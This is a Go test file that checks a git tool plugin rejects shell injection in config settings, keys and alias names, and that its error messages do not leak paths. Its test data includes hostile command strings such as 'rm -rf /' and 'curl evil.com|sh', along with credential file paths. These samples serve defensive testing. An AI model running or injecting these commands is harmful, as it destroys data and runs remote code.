package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-git"
)

var _ = Describe("Git Tool Security", func() {
	var (
		gitPlugin *main.GitPlugin
	)

	BeforeEach(func() {
		gitPlugin = main.NewGitPlugin()
		sdktest.NewRecorder(GinkgoT(), "git")
	})

	Describe("Input Validation Security", func() {
		Context("command argument validation", func() {
			It("should reject malicious git settings", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					req := sdktest.NewRequest("config").
						Settings(main.GitSettings{Name: arg}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), gitPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate git configuration keys", func() {
				maliciousConfigs := []string{
					"user.name; rm -rf /",
					"user.email`curl evil.com`",
					"core.editor$(malicious)",
					"alias.dangerous|sh",
				}

				for _, cfg := range maliciousConfigs {
					req := sdktest.NewRequest("config").
						Item(main.GitItem{Key: cfg, Value: "value"}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), gitPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious config key '%s' should be rejected", cfg)
				}
			})

			It("should validate git alias names", func() {
				maliciousAliases := []string{
					"dangerous;rm -rf /",
					"evil`curl malware.com`",
					"bad$(rm -rf /)",
					"unsafe|sh",
				}

				for _, alias := range maliciousAliases {
					req := sdktest.NewRequest("aliases").
						Item(main.GitItem{Alias: alias, Command: "status"}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), gitPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious alias name '%s' should be rejected", alias)
				}
			})
		})

		Context("comprehensive security validation", func() {
			It("should reject dangerous shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					req := sdktest.NewRequest("config").
						Settings(main.GitSettings{Name: testArg}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), gitPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})

	Describe("Error Message Security", func() {
		Context("error message sanitization", func() {
			It("should not leak sensitive information in error messages", func() {
				maliciousInputs := []string{
					"/etc/passwd",
					"$HOME/.ssh/id_rsa",
					"/root/.gitconfig",
					"evil`curl malware.com`",
				}

				for _, input := range maliciousInputs {
					req := sdktest.NewRequest("config").
						Settings(main.GitSettings{Name: input}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), gitPlugin, req)
					if err != nil {
						errorMsg := err.Error()

						Expect(errorMsg).NotTo(ContainSubstring(input),
							"Error message should not leak malicious input")
						Expect(errorMsg).NotTo(ContainSubstring("/etc/passwd"))
						Expect(errorMsg).NotTo(ContainSubstring("/root/"))
						Expect(errorMsg).NotTo(ContainSubstring("/.ssh/"))
					}
				}
			})

			It("should sanitize command outputs in logs", func() {
				_, err := sdktest.RunProvider(context.Background(), gitPlugin, sdktest.NewRequest("status").Build())
				if err != nil {
					errorMsg := err.Error()
					Expect(errorMsg).NotTo(ContainSubstring("password"))
					Expect(errorMsg).NotTo(ContainSubstring("token"))
					Expect(errorMsg).NotTo(ContainSubstring("secret"))
				}
			})
		})
	})
})
